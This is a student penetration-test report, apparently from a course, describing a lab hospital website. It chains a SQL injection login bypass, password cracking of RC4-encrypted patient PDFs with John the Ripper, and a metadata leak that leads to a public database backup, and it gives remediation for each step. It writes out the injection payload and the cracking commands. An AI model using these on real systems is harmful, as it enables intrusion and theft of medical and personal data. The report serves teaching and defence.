# Networkwalks-B084-Week4-Penetration-testing-project
<!DOCTYPE html>

<html lang="en">

<head>


</head>

<body>

<div class="topbar"><div class="topbar-in">



</div></div>



<div class="wrap">

<div class="hero">


<p>Black-box penetration test of <b>Mediroza General Hospital</b> — <a href="https://medirozahospital.com">medirozahospital.com</a>. Zero credentials to full exposure of patient reports, staff salaries and shareholder data in one chain.</p>

<div class="badges">

<img src="https://img.shields.io/badge/Severity-CRITICAL-red?style=flat-square" alt="Critical">

<img src="https://img.shields.io/badge/Type-Black--Box-blue?style=flat-square" alt="Black Box">

<img src="https://img.shields.io/badge/Status-Complete-success?style=flat-square" alt="Complete">

<img src="https://img.shields.io/badge/Environment-Controlled_Lab-yellow?style=flat-square" alt="Lab">

</div>


<div class="kpi">

<div><b class="c">2</b><span>CRITICAL</span></div>

<div><b class="h">2</b><span>HIGH</span></div>

<div><b class="m">1</b><span>MEDIUM</span></div>

<div><b class="l">30 + 10</b><span>STAFF + SHAREHOLDERS EXPOSED</span></div>

</div>

</div>



<div class="card">

<h2><i>📑</i> Contents</h2>

<div class="toc">

<a href="#exec"><span>01</span> Executive Summary</a>

<a href="#chain"><span>02</span> Attack Chain</a>

<a href="#findings"><span>03</span> Findings Summary</a>

<a href="#m1"><span>04</span> M1 — SQLi Login Bypass</a>

<a href="#m2"><span>05</span> M2 — PDF Cracking (RC4)</a>

<a href="#m3"><span>06</span> M3 — Metadata → Backup → Payroll</a>

<a href="#fix"><span>07</span> Fixes &amp; Remediation</a>

<a href="#evidence"><span>08</span> Evidence / Repo Structure</a>

</div>

</div>



<div class="card" id="exec">

<h2><i>🎯</i> 01 — Executive Summary</h2>

<p>An unauthenticated attacker could start from a public <code>robots.txt</code> file, bypass the login, download 3 confidential patient PDFs, crack them in seconds, read metadata that leaked an internal path, and download a public database backup containing <b>30 staff salaries</b> and <b>10 shareholders</b>.</p>

<p style="margin-top:10px"><b>Overall Risk: CRITICAL.</b> This is not 5 separate bugs — it is one chain where each weak control made the next one possible. Fixing any one of the Critical items breaks the chain.</p>

</div>



<div class="card" id="chain">

<h2><i>🔗</i> 02 — Attack Chain</h2>

<div class="chain">

<div><b>robots.txt</b><small>Recon</small></div><span>→</span>

<div><b>SQLi Bypass</b><small>Login — CWE-89</small></div><span>→</span>

<div><b>3 Patient PDFs</b><small>RC4 128-bit</small></div><span>→</span>

<div><b>Metadata Leak</b><small>exiftool</small></div>

</div>

<div class="chain">

<div><b>/old/ Backup</b><small>Public .sql</small></div><span>→</span>

<div><b>Staff Table</b><small>30 rows</small></div><span>→</span>

<div><b>Shareholders</b><small>10 rows</small></div><span>→</span>

<div><b>Full Impact</b><small>Payroll + Ownership</small></div>

</div>

</div>



<div class="card" id="findings">

<h2><i>📊</i> 03 — Findings Summary</h2>

<table>

<tr><th>ID</th><th>Finding</th><th>Severity</th><th>CWE</th></tr>

<tr><td><b>M1-01</b></td><td>SQL Injection — Login Bypass</td><td><span class="sev crit">CRITICAL</span></td><td>CWE-89</td></tr>

<tr><td><b>M1-02</b></td><td>Verbose Login Errors / User Enumeration</td><td><span class="sev med">MEDIUM</span></td><td>CWE-204</td></tr>

<tr><td><b>M2-01</b></td><td>Patient PDFs use Legacy RC4 128-bit + Weak Passwords</td><td><span class="sev high">HIGH</span></td><td>CWE-327</td></tr>

<tr><td><b>M3-01</b></td><td>PDFMetadata Leaks Internal Username + Backup Path</td><td><span class="sev high">HIGH</span></td><td>CWE-200</td></tr>

<tr><td><b>M3-02</b></td><td>Publicly Accessible DB Backup — <code>mediroza_db_backup_2019.sql</code></td><td><span class="sev crit">CRITICAL</span></td><td>CWE-538</td></tr>

</table>

</div>



<div class="card" id="m1">

<h2><i>🔓</i> 04 — M1: Initial Access — SQLi Login Bypass</h2>

<div class="finding"><div class="finding-head"><b>M1-01 — SQL Injection in Login</b><span class="sev crit">CRITICAL • CVSS 9.8</span></div><div class="finding-body">

<p><b>Recon:</b> <code>/robots.txt</code> exposed sensitive paths. Manual browsing + DevTools showed the login form.</p>

<p style="margin-top:8px"><b>Root Cause:</b> User input was concatenated directly into a SQL query. No prepared statements.</p>

<pre><b># Vulnerable pattern (illustrative)</b>

query = "SELECT * FROM users WHERE username = '" + user + "' AND password = '" + pw + "'"



<b># Bypass payload used</b>

Username: admin' OR '1'='1 --

Password: [anything]</pre>

<p><b>Result:</b> Logged in as admin without valid credentials. Inside the portal, 3 patient pathology PDFs were downloadable.</p>

<div class="shot">📸 EVIDENCE<img width="1920" height="891" alt="image" src="https://github.com/user-attachments/assets/f8b13cab-8da4-4c06-8ea6-98195a658d60" />
 — <br><small>

<h3>Fix — Prepared Statements</h3>

<pre><b># Python / PDO example</b>

cursor.execute("SELECT * FROM users WHERE username = %s AND password_hash = %s", (user, hash))

# + bcrypt password verification + generic error: "Invalid credentials"</pre>

</div></div>

</div>



<div class="card" id="m2">

<h2><i>📄</i> 05 — M2: Cracking — Patient PDFs (RC4)</h2>

<p>All 3 PDFs were encrypted, but with legacy <b>PDF 1.4 / 128-bit RC4</b> instead of AES-256, plus weak passwords. That made offline cracking trivial.</p>

<pre>qpdf --show-encryption patient_report_1.pdf

# → R = 4, V = 2, 128-bit RC4 ← WEAK



pdf2john patient_report_1.pdf > hash1.txt

john --wordlist=/usr/share/wordlists/rockyou.txt hash1.txt

john --show hash1.txt

# → Cracked in seconds</pre>

<table><tr><th>File</th><th>Encryption</th><th>Status</th></tr>

<tr><td>patient_report_1.pdf</td><td>RC4 128-bit</td><td>✅ Cracked</td></tr>

<tr><td>patient_report_2.pdf</td><td>RC4 128-bit</td><td>✅ Cracked</td></tr>

<tr><td>patient_report_3.pdf</td><td>RC4 128-bit</td><td>✅ Cracked</td></tr></table>

<div class="shot">📸 EVIDENCE — <code>evidence/m2-john-cracked.png</code> — john --show output</div>

<p class="small" style="color:#8b949e">⚠ Redact real patient names / lab results in the public repo. Show only that decryption succeeded.</p>

<h3>Fix — AES-256 PDF Encryption</h3>

<pre><b># pikepdf — force PDF 2.0 AES-256 R6</b>

import pikepdf

pdf = pikepdf.open("report.pdf")

pdf.save("report-secure.pdf",

encryption=pikepdf.Encryption(owner="STRONG-RANDOM-16+", user="STRONG-RANDOM-16+", R=6))</pre>

</div>



<div class="card" id="m3">

<h2><i>💰</i> 06 — M3: Metadata → Backup → Salaries &amp; Shareholders</h2>

<p>This is the finding that turns a patient-data leak into a business-data leak.</p>

<pre>exiftool unlocked1.pdf

# Author: j.malik

# Creator: Mediroza CMS 1.4.2

# Comments: old database and payroll exports moved to /old/



curl -sSL "https://medirozahospital.com/old/mediroza_db_backup_2019.sql" -o mediroza_db_backup_2019.sql

ls -lh mediroza_db_backup_2019.sql

# → 6.2K — downloaded with NO auth



grep -iE "CREATE TABLE|INSERT INTO|salary|share" mediroza_db_backup_2019.sql | head -n 80</pre>

<div class="shot">📸 EVIDENCE — <code>evidence/m3-exiftool.png</code> + <code>evidence/m3-backup.png</code></div>

<table><tr><th>Table</th><th>Columns</th><th>Rows</th></tr>

<tr><td><code>staff</code></td><td>full_name, job_title, department, email, phone, national_id, monthly_salary_zar, date_joined</td><td>30</td></tr>

<tr><td><code>shareholders</code></td><td>shareholder_name, share_percent, shares_held, share_class</td><td>10</td></tr></table>

<p style="margin-top:10px"><b>Impact:</b> Anyone on the internet could download full payroll + ownership. Enables extortion, fraud, identity theft, and competitive harm.</p>

<h3>Fix — Strip Metadata + Remove Backup</h3>

<pre><b># 1. Remove /old/ from web root NOW</b>

rm -rf /var/www/html/old/



<b># 2. Strip PDF metadata on export</b>

# pikepdf: pdf.open(...); with pdf.open_metadata() as m: m.clear()

# exiftool -all= file.pdf</pre>

</div>
<div class="card" id="fix">

<h2><i>🛠</i> 07 — Remediation Roadmap</h2>

<div class="timeline">

<div><b>P0 — TODAY:</b> Remove public backup, rotate credentials, audit logs, notify affected staff.</div>

<div><b>P1 — 7 DAYS:</b> Fix SQLi with prepared statements, enforce auth on all report downloads, move PDFs to secure portal with MFA.</div>

<div><b>P1 — 7 DAYS:</b> Re-encrypt PDFs with AES-256, strong random passwords, no PDF-only protection for sensitive data.</div>

<div><b>P2 — 30 DAYS:</b> Strip all metadata, block <code>.sql / .bak / .zip</code> in WAF, add security headers + rate limiting.</div>

<div><b>P2 — 30 DAYS:</b> Retest M1 → M3 and confirm closure.</div>

</div>

</div>



<div class="card" id="evidence">

<h2><i>🗂</i> 08 — Evidence &amp; Repo Structure</h2>

<pre>mediroza-pentest-report/

├── index.html ← this report (GitHub Pages)

├── README.md

├── evidence/

│ ├── m1-sqli-bypass.png

│ ├── m2-john-cracked.png

│ ├── m3-exiftool.png

│ └── m3-backup.png

└── scripts/ (optional)

├── fix_sqli.py

├── aes256_pdf_encrypt.py

└── scrub_pdf_metadata.py</pre>

<p><b>Methodology:</b> PTES / OWASP Top 10. <b>Tools:</b> Kali, curl, exiftool, qpdf, pdf2john, John, grep, DevTools.</p>

<p style="margin-top:10px;color:#8b949e;font-size:12px">Disclaimer: Controlled educational assessment, Batch B083 Week 4. All personal data redacted in public version. Full unredacted evidence shared privately with instructor / client only. Do not test systems without written permission.</p>

</div>



<div class="footer">Mediroza General Hospital — Penetration Testing Report<br>github.com/dripkahlid66-netizen/mediroza-pentest-report &nbsp;|&nbsp; Confidential — Educational Assessment</div>

</div>

</body>
